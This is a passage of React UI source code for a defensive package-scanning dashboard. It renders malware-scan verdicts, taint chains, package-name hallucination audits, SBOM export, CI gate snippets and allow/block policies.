                              <div style={{ display: 'flex', justifyContent: 'space-between' }}>
                                <strong className="mono">{d.package_name}</strong>
                                <span className={verdictBadgeClass(d.verdict)}>{d.verdict} ({pct(d.overall_risk)})</span>
                              </div>
                              <div style={{ fontSize: 11, color: 'var(--text-muted)', marginTop: 4 }}>{d.rationale}</div>
                            </div>
                          ))}
                        </div>
                      </div>
                    )}
                  </div>
                )}

                {scanError && <div style={{ marginTop: 10, color: 'var(--danger)', fontSize: 13 }}>{scanError}</div>}
              </div>

              {scanResult && (
                <>
                  <div className="grid-4" style={{ marginBottom: 16 }}>
                    <div className="card">
                      <div className="kpi-label">Security Verdict</div>
                      <div style={{ marginTop: 10 }}>
                        <span className={verdictBadgeClass(scanResult.verdict)}>
                          {scanResult.verdict === 'BENIGN' ? <ShieldCheck size={13} /> : <ShieldAlert size={13} />}
                          {scanResult.verdict}
                        </span>
                      </div>
                      <div style={{ marginTop: 8, fontSize: 11, color: 'var(--text-muted)' }}>
                        v{scanResult.version} · {scanResult.scan_latency_ms} ms {scanResult.cached ? '(cached)' : ''}
                      </div>
                    </div>
                    <div className="card">
                      <div className="kpi-label">Composite Risk Score</div>
                      <div
                        className="kpi-value"
                        style={{
                          color: scanResult.overall_risk >= 0.7 ? 'var(--danger)' : scanResult.overall_risk >= 0.4 ? 'var(--warn)' : 'var(--safe)',
                        }}
                      >
                        {pct(scanResult.overall_risk)}
                      </div>
                      <div className="progress-track" style={{ marginTop: 8 }}>
                        <div
                          className="progress-fill"
                          style={{
                            width: pct(scanResult.overall_risk),
                            background: scanResult.overall_risk >= 0.7 ? 'var(--danger)' : scanResult.overall_risk >= 0.4 ? 'var(--warn)' : 'var(--safe)',
                          }}
                        />
                      </div>
                    </div>
                    <div className="card">
                      <div className="kpi-label">Intent-to-AST Divergence</div>
                      <div className="kpi-value">{pct(scanResult.intent_divergence)}</div>
                      <div style={{ marginTop: 8, fontSize: 11, color: 'var(--text-muted)' }}>
                        HGAT Graph Score: {pct(scanResult.hgat_score)}
                      </div>
                    </div>
                    <div className="card">
                      <div className="kpi-label">Slopsquatting Risk</div>
                      <div className="kpi-value">{pct(scanResult.slopsquatting.risk_score)}</div>
                      <div style={{ marginTop: 8, fontSize: 11, color: 'var(--text-muted)' }}>
                        {scanResult.slopsquatting.nearest_popular_package
                          ? `Nearest: ${scanResult.slopsquatting.nearest_popular_package} (d=${scanResult.slopsquatting.edit_distance})`
                          : 'Custom snippet'}
                      </div>
                    </div>
                  </div>

                  <div
                    className="card"
                    style={{
                      marginBottom: 16,
                      borderColor: scanResult.verdict === 'BENIGN' ? 'var(--safe-border)' : 'var(--danger-border)',
                      background: scanResult.verdict === 'BENIGN' ? 'var(--safe-soft)' : 'var(--danger-soft)',
                    }}
                  >
                    <div style={{ fontSize: 13, fontWeight: 600 }}>{scanResult.security_rationale}</div>
                    <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', gap: 10, flexWrap: 'wrap', marginTop: 10 }}>
                      <div style={{ display: 'flex', gap: 6, flexWrap: 'wrap' }}>
                        {(scanResult.mitre_ttps || []).map((t) => (
                          <span key={t.technique_id} className="badge badge-neutral">
                            MITRE {t.technique_id} · {t.tactic}
                          </span>
                        ))}
                      </div>
                      <button className="btn btn-sm btn-primary" onClick={replayKillChain}>
                        <Sparkles size={13} /> Replay Attack Kill-Chain
                      </button>
                    </div>
                    {replayStep > 0 && (
                      <div className="grid-4" style={{ marginTop: 12 }}>
                        {[
                          { step: 1, title: '1. Entry / Slopsquat', desc: scanResult.slopsquatting?.is_slopsquatted ? `Mimics ${scanResult.slopsquatting.nearest_popular_package}` : 'Direct dependency import' },
                          { step: 2, title: '2. Execution Trigger', desc: scanResult.install_hooks_detected?.[0] || 'Module import / runtime call' },
                          { step: 3, title: '3. Secret / De-obf', desc: scanResult.decoded_payloads?.[0] || scanResult.taint_chains?.[0]?.source || 'Environment & token access' },
                          { step: 4, title: '4. SlopShield Gate', desc: `Verdict: ${scanResult.verdict} (${pct(scanResult.overall_risk)})` },
                        ].map((s) => (
                          <div key={s.step} className={`killchain-step ${replayStep >= s.step ? 'active' : ''}`}>
                            <div style={{ fontSize: 11, fontWeight: 700 }}>{s.title}</div>
                            <div style={{ fontSize: 11, color: 'var(--text-secondary)', marginTop: 3 }}>{s.desc}</div>
                          </div>
                        ))}
                      </div>
                    )}
                    {scanResult.decoded_payloads?.length > 0 && (
                      <div style={{ marginTop: 10, padding: '8px 10px', borderRadius: 8, background: 'var(--bg-input)', fontSize: 12 }}>
                        <strong>Statically Decoded Base64 Payloads:</strong>{' '}
                        <span className="mono">{scanResult.decoded_payloads.join(' | ')}</span>
                      </div>
                    )}
                  </div>

                  <div className="grid-1-2">
                    <div style={{ display: 'grid', gap: 16, alignContent: 'start' }}>
                      <div className="card">
                        <h3 className="card-title">4-Axis Threat Telemetry Radar</h3>
                        <RiskRadarSVG scanResult={scanResult} />
                      </div>

                      <div className="card">
                        <h3 className="card-title">Cross-Modal Capability Alignment</h3>
                        <div className="table-wrap">
                          <table>
                            <thead>
                              <tr>
                                <th>Capability</th>
                                <th>README</th>
                                <th>AST</th>
                                <th>Status</th>
                              </tr>
                            </thead>
                            <tbody>
                              {scanResult.capability_matrix.length === 0 ? (
                                <tr>
                                  <td colSpan={4} style={{ color: 'var(--text-muted)' }}>No sensitive capabilities detected.</td>
                                </tr>
                              ) : (
                                scanResult.capability_matrix.map((row) => (
                                  <tr key={row.capability}>
                                    <td className="mono">{row.capability}</td>
                                    <td>{row.declared_in_readme ? 'Yes' : 'No'}</td>
                                    <td>{row.observed_in_ast ? 'Yes' : 'No'}</td>
                                    <td>
                                      <span
                                        className={
                                          row.status === 'stealth_undocumented'
                                            ? 'badge badge-malicious'
                                            : row.status === 'aligned'
                                            ? 'badge badge-benign'
                                            : 'badge badge-neutral'
                                        }
                                      >
                                        {row.status.replace('_', ' ')}
                                      </span>
                                    </td>
                                  </tr>
                                ))
                              )}
                            </tbody>
                          </table>
                        </div>
                      </div>
                    </div>

                    <div className="card">
                      <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: 12 }}>
                        <h3 className="card-title" style={{ margin: 0 }}>
                          Static Taint-Flow Swimlanes ({scanResult.taint_chains.length})
                        </h3>
                        <button className="btn btn-sm" onClick={() => selectTab('forensics')}>
                          Inspect Source Code <ArrowRight size={13} />
                        </button>
                      </div>

                      {scanResult.install_hooks_detected.length > 0 && (
                        <div style={{ padding: '10px 12px', borderRadius: 8, background: 'var(--warn-soft)', border: '1px solid var(--warn-border)', fontSize: 12, marginBottom: 12 }}>
                          <strong>Install-Time Execution Hook:</strong>{' '}
                          <span className="mono">{scanResult.install_hooks_detected.join(' | ')}</span>
                        </div>
                      )}

                      {scanResult.taint_chains.length === 0 ? (
                        <div style={{ padding: 24, textAlign: 'center', color: 'var(--text-muted)', fontSize: 13 }}>
                          No Source → Sink exfiltration chains detected in AST.
                        </div>
                      ) : (
                        scanResult.taint_chains.map((chain) => (
                          <div key={chain.chain_id} className="taint-swimlane">
                            <div className="taint-node">
                              <div className="taint-node-stage">Source</div>
                              <div className="taint-node-sym">{chain.source}</div>
                            </div>
                            <ArrowRight size={16} color="#ef4444" />
                            {chain.transform && (
                              <>
                                <div className="taint-node">
                                  <div className="taint-node-stage">Transform</div>
                                  <div className="taint-node-sym">{chain.transform}</div>
                                </div>
                                <ArrowRight size={16} color="#ef4444" />
                              </>
                            )}
                            <div className="taint-node" style={{ borderColor: 'var(--danger-border)' }}>
                              <div className="taint-node-stage" style={{ color: 'var(--danger)' }}>
                                Sink ({chain.file})
                              </div>
                              <div className="taint-node-sym">{chain.sink}</div>
                            </div>
                          </div>
                        ))
                      )}

                      <h4 style={{ fontSize: 13, margin: '16px 0 8px' }}>AST Findings ({scanResult.taint_findings.length})</h4>
                      <div className="table-wrap">
                        <table>
                          <thead>
                            <tr>
                              <th>File : Line</th>
                              <th>Stage</th>
                              <th>Symbol</th>
                              <th>Severity</th>
                            </tr>
                          </thead>
                          <tbody>
                            {scanResult.taint_findings.map((f) => (
                              <tr key={f.id}>
                                <td className="mono">{f.file}:{f.line}</td>
                                <td>{f.stage}</td>
                                <td className="mono">{f.symbol}</td>
                                <td>
                                  <span className={f.severity === 'critical' || f.severity === 'high' ? 'badge badge-malicious' : 'badge badge-suspicious'}>
                                    {f.severity}
                                  </span>
                                </td>
                              </tr>
                            ))}
                          </tbody>
                        </table>
                      </div>
                    </div>
                  </div>
                </>
              )}
            </>
          )}

          {activeTab === 'watchlist' && (
            <>
              <div className="page-header">
                <div>
                  <h1 className="page-title">Autonomous AI Sentinel Watchlist</h1>
                  <p className="page-subtitle">
                    Background AI monitor polling watched packages and GitHub repositories every {monitorStatus?.interval_seconds ?? 45}s with automatic AI triage.
                  </p>
                </div>
                <button className="btn btn-primary" onClick={triggerSweepNow} disabled={sweeping}>
                  <RefreshCw size={15} /> {sweeping ? 'Sweeping...' : 'Run AI Sweep Now'}
                </button>
              </div>

              <div className="card" style={{ marginBottom: 16 }}>
                <form onSubmit={addWatchTarget} className="search-bar">
                  <select className="select" value={watchType} onChange={(e) => setWatchType(e.target.value)}>
                    <option value="package">Package</option>
                    <option value="github_repo">GitHub Repo URL</option>
                  </select>
                  <select className="select" value={watchEco} onChange={(e) => setWatchEco(e.target.value)}>
                    <option value="pypi">PyPI</option>
                    <option value="npm">npm</option>
                  </select>
                  <input
                    className="input input-grow"
                    value={watchTarget}
                    onChange={(e) => setWatchTarget(e.target.value)}
                    placeholder="Package name or https://github.com/owner/repo"
                  />
                  <button className="btn btn-primary" type="submit">
                    <Plus size={14} /> Add to Watchlist
                  </button>
                </form>
              </div>

              <div className="card">
                <div className="table-wrap">
                  <table>
                    <thead>
                      <tr>
                        <th>Target</th>
                        <th>Type</th>
                        <th>Eco</th>
                        <th>Verdict</th>
                        <th>Risk</th>
                        <th>AI Sentinel Triage</th>
                        <th></th>
                      </tr>
                    </thead>
                    <tbody>
                      {watchlist.map((w) => (
                        <tr key={w.id}>
                          <td className="mono" style={{ fontWeight: 600 }}>{w.target_value}</td>
                          <td>{w.target_type}</td>
                          <td>{w.ecosystem}</td>
                          <td><span className={verdictBadgeClass(w.last_verdict)}>{w.last_verdict}</span></td>
                          <td className="mono">{pct(w.last_risk)}</td>
                          <td style={{ fontSize: 12, color: 'var(--text-secondary)' }}>{w.ai_triage_summary}</td>
                          <td>
                            <button className="btn btn-sm" onClick={() => deleteWatchTarget(w.id)}>
                              <Trash2 size={13} />
                            </button>
                          </td>
                        </tr>
                      ))}
                    </tbody>
                  </table>
                </div>
              </div>
            </>
          )}

          {activeTab === 'copilot' && (
            <>
              <div className="page-header">
                <div>
                  <h1 className="page-title">AI Security Copilot</h1>
                  <p className="page-subtitle">
                    Connect Gemini, OpenAI, or local Ollama (or use the built-in semantic engine) to reconstruct attack kill chains and remediate findings.
                  </p>
                </div>
                <button className="btn btn-primary" onClick={runAiAudit} disabled={aiLoading || !scanResult}>
                  <Sparkles size={15} /> {aiLoading ? 'Generating Audit...' : 'Run AI Kill-Chain Audit'}
                </button>
              </div>

              <div className="card" style={{ marginBottom: 16 }}>
                <div className="search-bar">
                  <select className="select" value={aiProvider} onChange={(e) => setAiProvider(e.target.value)}>
                    <option value="local">Built-in Semantic Engine (Offline)</option>
                    <option value="gemini">Google Gemini API</option>
                    <option value="openai">OpenAI API</option>
                    <option value="ollama">Local Ollama (127.0.0.1:11434)</option>
                  </select>
                  {aiProvider !== 'local' && (
                    <>
                      <input
                        className="input input-grow"
                        type="password"
                        placeholder={aiProvider === 'ollama' ? 'No API key needed for Ollama' : 'Enter API Key...'}
                        value={aiApiKey}
                        onChange={(e) => setAiApiKey(e.target.value)}
                      />
                      <input className="input" placeholder="Model (optional)" value={aiModel} onChange={(e) => setAiModel(e.target.value)} />
                    </>
                  )}
                </div>
              </div>

              <div className="grid-2">
                <div className="card">
                  <h3 className="card-title">AI Kill-Chain Audit — {scanResult?.package_name || 'No package scanned'}</h3>
                  {aiAudit ? (
                    <div style={{ fontSize: 13, lineHeight: 1.65 }}>
                      <div style={{ display: 'flex', gap: 8, marginBottom: 12, flexWrap: 'wrap' }}>
                        <span className="badge badge-neutral">Provider: {aiAudit.provider_used}</span>
                        <span className="badge badge-benign">Safe Alternative: {aiAudit.safe_alternative}</span>
                      </div>
                      <div style={{ whiteSpace: 'pre-wrap' }}>{aiAudit.audit_markdown}</div>
                    </div>
                  ) : (
                    <div style={{ color: 'var(--text-muted)', fontSize: 13 }}>
                      Click <strong>Run AI Kill-Chain Audit</strong> above to analyze the current scan.
                    </div>
                  )}
                </div>

                <div className="card" style={{ display: 'flex', flexDirection: 'column', gap: 12 }}>
                  <h3 className="card-title" style={{ margin: 0 }}>Interactive Copilot Q&A</h3>
                  <div className="preset-row" style={{ marginTop: 0 }}>
                    {['Why is this package risky?', 'How do I block this in GitHub CI?', 'Explain the taint chain.'].map((q) => (
                      <button key={q} className="preset-chip" onClick={() => sendCopilotQuestion(q)}>
                        {q}
                      </button>
                    ))}
                  </div>
                  <div style={{ flex: 1, minHeight: 220, maxHeight: 320, overflowY: 'auto', background: 'var(--bg-input)', borderRadius: 8, padding: 12, border: '1px solid var(--border-subtle)', display: 'grid', gap: 10, alignContent: 'start' }}>
                    {chatHistory.length === 0 ? (
                      <div style={{ color: 'var(--text-muted)', fontSize: 12 }}>Ask a question about {scanResult?.package_name || 'the active scan'}...</div>
                    ) : (
                      chatHistory.map((m, i) => (
                        <div key={i} style={{ padding: 10, borderRadius: 8, background: m.role === 'user' ? 'var(--accent-indigo-soft)' : 'var(--bg-chip)', border: '1px solid var(--border-subtle)', fontSize: 13 }}>
                          <strong>{m.role === 'user' ? 'You' : `Copilot (${m.provider || 'local'})`}:</strong>
                          <div style={{ marginTop: 4, whiteSpace: 'pre-wrap' }}>{m.text}</div>
                        </div>
                      ))
                    )}
                  </div>
                  <div className="search-bar">
                    <input
                      className="input input-grow"
                      value={chatInput}
                      onChange={(e) => setChatInput(e.target.value)}
                      placeholder="Ask Copilot about lines, remediation, or CI gates..."
                      onKeyDown={(e) => e.key === 'Enter' && sendCopilotQuestion()}
                    />
                    <button className="btn btn-primary" onClick={() => sendCopilotQuestion()}>Send</button>
                  </div>
                </div>
              </div>
            </>
          )}

          {activeTab === 'redteam' && (
            <>
              <div className="page-header">
                <div>
                  <h1 className="page-title">AI Hallucination & Slopsquatting Red-Team</h1>
                  <p className="page-subtitle">
                    Test developer prompts to see which package names LLMs hallucinate—and audit them before attackers register them.
                  </p>
                </div>
              </div>

              <div className="card" style={{ marginBottom: 16 }}>
                <div className="search-bar">
                  <select className="select" value={rtEco} onChange={(e) => setRtEco(e.target.value)}>
                    <option value="pypi">PyPI</option>
                    <option value="npm">npm</option>
                  </select>
                  <input className="input input-grow" value={rtPrompt} onChange={(e) => setRtPrompt(e.target.value)} placeholder="Describe a coding task..." />
                  <button className="btn btn-primary" onClick={runRedTeam} disabled={rtLoading}>
                    <Crosshair size={15} /> {rtLoading ? 'Simulating...' : 'Run Hallucination Audit'}
                  </button>
                </div>
              </div>

              {rtResult && (
                <div className="card">
                  <h3 className="card-title">Audited LLM Package Recommendations ({rtResult.provider_used})</h3>
                  <div className="table-wrap">
                    <table>
                      <thead>
                        <tr>
                          <th>Recommended Package</th>
                          <th>Verdict</th>
                          <th>Risk</th>
                          <th>Slopsquatting</th>
                          <th>Nearest Target</th>
                          <th>Action</th>
                        </tr>
                      </thead>
                      <tbody>
                        {rtResult.audited_packages.map((p) => (
                          <tr key={p.package_name}>
                            <td className="mono" style={{ fontWeight: 600 }}>{p.package_name}</td>
                            <td><span className={verdictBadgeClass(p.verdict)}>{p.verdict}</span></td>
                            <td className="mono">{pct(p.overall_risk)}</td>
                            <td>{p.is_slopsquatted ? <span className="badge badge-malicious">Vulnerable</span> : <span className="badge badge-benign">Verified</span>}</td>
                            <td className="mono">{p.nearest_popular || '-'}</td>
                            <td>
                              <button
                                className="btn btn-sm"
                                onClick={() => {
                                  setPkgName(p.package_name)
                                  setEcosystem(rtResult.ecosystem)
                                  selectTab('scanner')
                                  runPackageScan(p.package_name, rtResult.ecosystem, false)
                                }}
                              >
                                Inspect
                              </button>
                            </td>
                          </tr>
                        ))}
                      </tbody>
                    </table>
                  </div>
                </div>
              )}
            </>
          )}

          {activeTab === 'forensics' && scanResult && (
            <>
              <div className="page-header">
                <div>
                  <h1 className="page-title">Taint & Code Forensics</h1>
                  <p className="page-subtitle">
                    Line-highlighted AST inspection and Shannon entropy profiling for <span className="mono">{scanResult.package_name}</span>.
                  </p>
                </div>
              </div>

              <div className="grid-1-2">
                <div style={{ display: 'grid', gap: 16, alignContent: 'start' }}>
                  <div className="card">
                    <h3 className="card-title">Extracted Files</h3>
                    <div style={{ display: 'grid', gap: 6 }}>
                      {Object.keys(scanResult.source_files).map((fname) => (
                        <button
                          key={fname}
                          className={`btn btn-sm ${selectedFile === fname ? 'btn-primary' : ''}`}
                          style={{ justifyContent: 'space-between' }}
                          onClick={() => setSelectedFile(fname)}
                        >
                          <span className="mono">{fname}</span>
                        </button>
                      ))}
                    </div>
                  </div>

                  <div className="card">
                    <h3 className="card-title">Shannon Entropy Profiler</h3>
                    {scanResult.entropy_reports.map((er) => (
                      <div key={er.file} style={{ marginBottom: 12, fontSize: 12 }}>
                        <div style={{ display: 'flex', justifyContent: 'space-between' }}>
                          <span className="mono">{er.file}</span>
                          <span>
                            File: <strong>{er.shannon_entropy}</strong> · Max Literal: <strong>{er.max_literal_entropy}</strong>
                          </span>
                        </div>
                        <div className="progress-track" style={{ marginTop: 5 }}>
                          <div
                            className="progress-fill"
                            style={{
                              width: `${Math.min(100, (er.max_literal_entropy / 6.0) * 100)}%`,
                              background: er.obfuscation_flagged ? 'var(--danger)' : 'var(--accent-indigo)',
                            }}
                          />
                        </div>
                      </div>
                    ))}
                  </div>
                </div>

                <div className="card">
                  <h3 className="card-title">Source Inspector — {selectedFile || 'None'}</h3>
                  <div className="code-viewer">
                    {(scanResult.source_files[selectedFile] || '').split('\n').map((line, i) => {
                      const ln = i + 1
                      const isFlagged = flaggedLines.has(ln)
                      return (
                        <div key={ln} className={`code-line ${isFlagged ? 'flagged' : ''}`}>
                          <span className="code-ln">{ln}</span>
                          <span className="code-text">{line}</span>
                        </div>
                      )
                    })}
                  </div>
                </div>
              </div>
            </>
          )}

          {activeTab === 'manifest' && (
            <>
              <div className="page-header">
                <div>
                  <h1 className="page-title">Manifest & CycloneDX SBOM Audit</h1>
                  <p className="page-subtitle">
                    Audit an entire requirements.txt, package.json, or public GitHub repository and export a CycloneDX 1.5 SBOM.
                  </p>
                </div>
                <button className="btn" onClick={downloadCycloneDX}>
                  <Download size={15} /> Export CycloneDX 1.5 SBOM
                </button>
              </div>

              <div className="card" style={{ marginBottom: 16 }}>
                <div className="search-bar" style={{ marginBottom: 12 }}>
                  <select className="select" value={manifestEco} onChange={(e) => setManifestEco(e.target.value)}>
                    <option value="pypi">PyPI (requirements.txt)</option>
                    <option value="npm">npm (package.json)</option>
                  </select>
                  <input className="input input-grow" value={githubUrl} onChange={(e) => setGithubUrl(e.target.value)} placeholder="Optional GitHub Repo URL" />
                  <button className="btn btn-primary" onClick={runManifestAudit} disabled={manifestLoading}>
                    <PackageCheck size={15} /> {manifestLoading ? 'Scanning Tree...' : 'Scan Dependencies'}
                  </button>
                </div>
                <textarea className="textarea" rows={5} value={manifestText} onChange={(e) => setManifestText(e.target.value)} disabled={Boolean(githubUrl.trim())} />
              </div>

              {manifestRes && (
                <div className="card">
                  <div style={{ display: 'flex', gap: 16, marginBottom: 14, flexWrap: 'wrap' }}>
                    <span className="badge badge-neutral">Total: {manifestRes.total_dependencies}</span>
                    <span className="badge badge-malicious">Malicious: {manifestRes.malicious_count}</span>
                    <span className="badge badge-suspicious">Suspicious: {manifestRes.suspicious_count}</span>
                    <span className="badge badge-benign">Benign: {manifestRes.benign_count}</span>
                  </div>
                  <div className="table-wrap">
                    <table>
                      <thead>
                        <tr>
                          <th>Package</th>
                          <th>Version</th>
                          <th>Verdict</th>
                          <th>Risk</th>
                          <th>Intent Div</th>
                          <th>Rationale</th>
                        </tr>
                      </thead>
                      <tbody>
                        {manifestRes.dependencies.map((d) => (
                          <tr key={d.package_name}>
                            <td className="mono" style={{ fontWeight: 600 }}>{d.package_name}</td>
                            <td className="mono">{d.version_spec}</td>
                            <td><span className={verdictBadgeClass(d.verdict)}>{d.verdict}</span></td>
                            <td className="mono">{pct(d.overall_risk)}</td>
                            <td className="mono">{pct(d.intent_divergence)}</td>
                            <td style={{ fontSize: 12, color: 'var(--text-secondary)' }}>{d.top_reason}</td>
                          </tr>
                        ))}
                      </tbody>
                    </table>
                  </div>
                </div>
              )}
            </>
          )}

          {activeTab === 'research' && (
            <>
              <div className="page-header">
                <div>
                  <h1 className="page-title">IEEE Research & Ablation Lab</h1>
                  <p className="page-subtitle">
                    Live comparative evaluation against Metadata-Only, GuardDog-style static rules, and AST-GNN baselines.
                  </p>
                </div>
                <div style={{ display: 'flex', gap: 8 }}>
                  <button className="btn" onClick={() => navigator.clipboard?.writeText(latexTable)}>
                    <Copy size={15} /> Copy IEEE LaTeX Table
                  </button>
                  <button className="btn btn-primary" onClick={fetchBenchmarks}>
                    <RefreshCw size={15} /> Refresh Benchmarks
                  </button>
                </div>
              </div>

              {benchmarks && (
                <>
                  <div className="grid-2" style={{ marginBottom: 16 }}>
                    <div className="card">
                      <h3 className="card-title">F1-Score vs. False Positive Rate (Ablation)</h3>
                      <svg viewBox="0 0 520 220" style={{ width: '100%', height: 'auto' }}>
                        {benchmarks.metrics.map((m, idx) => {
                          const y = 18 + idx * 50
                          const f1W = m.f1_score * 240
                          const fprW = m.fpr * 240
                          return (
                            <g key={m.model_name}>
                              <text x="0" y={y + 12} fontSize="11" fill="currentColor" fontWeight="600">
                                {m.model_name}
                              </text>
                              <rect x="210" y={y} width={f1W} height="12" rx="4" fill="#6366f1" />
                              <text x={216 + f1W} y={y + 10} fontSize="10" fill="#818cf8" fontWeight="700">
                                F1 {(m.f1_score * 100).toFixed(1)}%
                              </text>
                              <rect x="210" y={y + 16} width={Math.max(4, fprW)} height="10" rx="4" fill="#ef4444" />
                              <text x={216 + Math.max(4, fprW)} y={y + 25} fontSize="10" fill="#f87171">
                                FPR {(m.fpr * 100).toFixed(1)}%
                              </text>
                            </g>
                          )
                        })}
                      </svg>
                    </div>

                    <div className="card">
                      <h3 className="card-title">Confusion Matrix & Key Findings</h3>
                      <div className="grid-4" style={{ marginBottom: 14 }}>
                        <div style={{ padding: 10, background: 'var(--safe-soft)', borderRadius: 8 }}>
                          <div className="kpi-label">True Pos</div>
                          <div className="kpi-value" style={{ fontSize: 20 }}>{benchmarks.confusion_matrix.tp}</div>
                        </div>
                        <div style={{ padding: 10, background: 'var(--safe-soft)', borderRadius: 8 }}>
                          <div className="kpi-label">True Neg</div>
                          <div className="kpi-value" style={{ fontSize: 20 }}>{benchmarks.confusion_matrix.tn}</div>
                        </div>
                        <div style={{ padding: 10, background: 'var(--danger-soft)', borderRadius: 8 }}>
                          <div className="kpi-label">False Pos</div>
                          <div className="kpi-value" style={{ fontSize: 20 }}>{benchmarks.confusion_matrix.fp}</div>
                        </div>
                        <div style={{ padding: 10, background: 'var(--danger-soft)', borderRadius: 8 }}>
                          <div className="kpi-label">False Neg</div>
                          <div className="kpi-value" style={{ fontSize: 20 }}>{benchmarks.confusion_matrix.fn}</div>
                        </div>
                      </div>
                      {benchmarks.ablation_notes.map((n, i) => (
                        <div key={i} style={{ fontSize: 12, color: 'var(--text-secondary)', marginBottom: 6 }}>
                          • {n}
                        </div>
                      ))}
                    </div>
                  </div>

                  <div className="card">
                    <h3 className="card-title">IEEE Baseline Comparison Table</h3>
                    <div className="table-wrap">
                      <table>
                        <thead>
                          <tr>
                            <th>Model</th>
                            <th>Precision</th>
                            <th>Recall</th>
                            <th>F1-Score</th>
                            <th>FPR</th>
                            <th>AUC-ROC</th>
                            <th>Mean Latency</th>
                          </tr>
                        </thead>
                        <tbody>
                          {benchmarks.metrics.map((m) => (
                            <tr key={m.model_name}>
                              <td style={{ fontWeight: 600 }}>{m.model_name}</td>
                              <td className="mono">{(m.precision * 100).toFixed(2)}%</td>
                              <td className="mono">{(m.recall * 100).toFixed(2)}%</td>
                              <td className="mono" style={{ fontWeight: 700, color: 'var(--accent-cyan)' }}>
                                {(m.f1_score * 100).toFixed(2)}%
                              </td>
                              <td className="mono">{(m.fpr * 100).toFixed(2)}%</td>
                              <td className="mono">{m.auc_roc.toFixed(3)}</td>
                              <td className="mono">{m.mean_latency_ms} ms</td>
                            </tr>
                          ))}
                        </tbody>
                      </table>
                    </div>
                  </div>
                </>
              )}
            </>
          )}

          {activeTab === 'integrations' && (
            <>
              <div className="page-header">
                <div>
                  <h1 className="page-title">CI/CD & Developer CLI Integrations</h1>
                  <p className="page-subtitle">
                    Drop-in security gates for GitHub Actions, PowerShell/Bash package managers, and SARIF code scanning.
                  </p>
                </div>
              </div>

              <div className="grid-2">
                <div className="card">
                  <h3 className="card-title">GitHub Actions Supply-Chain Gate (.github/workflows/slopshield.yml)</h3>
                  <pre className="code-viewer" style={{ padding: 14, margin: 0 }}>{`name: SlopShield Supply-Chain Gate
on: [push, pull_request]
jobs:
  audit:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Audit requirements.txt via SlopShield
        run: |
          python cli/slopshield_cli.py pip install -r requirements.txt`}</pre>
                </div>
                <div className="card">
                  <h3 className="card-title">PowerShell Pre-Install Wrapper ($PROFILE)</h3>
                  <pre className="code-viewer" style={{ padding: 14, margin: 0 }}>{`function spip {
  param([string]$cmd, [string]$pkg)
  D:\\slopshield\\backend\\.venv\\Scripts\\python.exe \`
    D:\\slopshield\\cli\\slopshield_cli.py pip $cmd $pkg
}
# Usage: spip install date-format-helper-ai`}</pre>
                </div>
              </div>
            </>
          )}

          {activeTab === 'policy' && (
            <>
              <div className="page-header">
                <div>
                  <h1 className="page-title">Policy & Quarantine Vault</h1>
                  <p className="page-subtitle">Configure pre-install CLI/API risk gates and explicit package allowlists or blocklists.</p>
                </div>
              </div>

              <div className="grid-2">
                <div className="card">
                  <h3 className="card-title">Enforcement Thresholds</h3>
                  <div style={{ display: 'grid', gap: 14, fontSize: 13 }}>
                    <label>
                      Block Threshold: <strong className="mono">{pct(policy.block_threshold)}</strong>
                      <input type="range" min="0.3" max="0.95" step="0.05" value={policy.block_threshold} onChange={(e) => savePolicy({ ...policy, block_threshold: parseFloat(e.target.value) })} style={{ width: '100%' }} />
                    </label>
                    <label>
                      Warn Threshold: <strong className="mono">{pct(policy.warn_threshold)}</strong>
                      <input type="range" min="0.1" max="0.7" step="0.05" value={policy.warn_threshold} onChange={(e) => savePolicy({ ...policy, warn_threshold: parseFloat(e.target.value) })} style={{ width: '100%' }} />
                    </label>
                    <label style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
                      <input type="checkbox" checked={policy.block_hallucination_suffixes} onChange={(e) => savePolicy({ ...policy, block_hallucination_suffixes: e.target.checked })} />
                      Flag LLM hallucination suffixes (-ai, -helper, -utils)
                    </label>
                    <label style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
                      <input type="checkbox" checked={policy.block_install_hooks} onChange={(e) => savePolicy({ ...policy, block_install_hooks: e.target.checked })} />
                      Auto-block install-time hooks (postinstall / setup.py)
                    </label>
                  </div>
                </div>

                <div className="card">
                  <h3 className="card-title">Package Allowlist / Blocklist</h3>
                  <form onSubmit={addQuarantineRule} className="search-bar" style={{ marginBottom: 12 }}>
                    <select className="select" value={newRuleEco} onChange={(e) => setNewRuleEco(e.target.value)}>
                      <option value="pypi">PyPI</option>
                      <option value="npm">npm</option>
                    </select>
                    <input className="input input-grow" placeholder="Package name..." value={newRulePkg} onChange={(e) => setNewRulePkg(e.target.value)} />
                    <select className="select" value={newRuleAction} onChange={(e) => setNewRuleAction(e.target.value)}>
                      <option value="BLOCK">BLOCK</option>
                      <option value="ALLOW">ALLOW</option>
                    </select>
                    <button className="btn btn-primary" type="submit">
                      <Plus size={14} /> Add Rule
                    </button>
                  </form>

                  <div className="table-wrap">
                    <table>
                      <thead>
                        <tr>
                          <th>Package</th>
                          <th>Eco</th>
                          <th>Action</th>
                          <th></th>
                        </tr>
                      </thead>
                      <tbody>
                        {rules.map((r) => (
                          <tr key={r.id}>
                            <td className="mono">{r.package_name}</td>
                            <td>{r.ecosystem}</td>
                            <td>
                              <span className={r.action === 'BLOCK' ? 'badge badge-malicious' : 'badge badge-benign'}>{r.action}</span>
                            </td>
                            <td>
                              <button className="btn btn-sm" onClick={() => removeRule(r.id)}>
                                <Trash2 size={13} />
                              </button>
                            </td>
                          </tr>
                        ))}
                      </tbody>
                    </table>
                  </div>
                </div>
              </div>
            </>
          )}

          {activeTab === 'alerts' && (
            <>
              <div className="page-header">
                <div>
                  <h1 className="page-title">Security Incident Feed</h1>
                  <p className="page-subtitle">SQLite-persisted log of blocked and suspicious supply-chain events.</p>
                </div>
                <input className="input" placeholder="Filter by package or verdict..." value={alertFilter} onChange={(e) => setAlertFilter(e.target.value)} />
              </div>

              <div className="card">
                <div className="table-wrap">
                  <table>
                    <thead>
                      <tr>
                        <th>Time (UTC)</th>
                        <th>Package</th>
                        <th>Eco</th>
                        <th>Verdict</th>
                        <th>Risk</th>
                        <th>Summary</th>
                      </tr>
                    </thead>
                    <tbody>
                      {filteredAlerts.map((a) => (
                        <tr key={a.id}>
                          <td className="mono" style={{ fontSize: 11 }}>{a.created_at.slice(0, 19).replace('T', ' ')}</td>
                          <td className="mono" style={{ fontWeight: 600 }}>{a.package_name}</td>
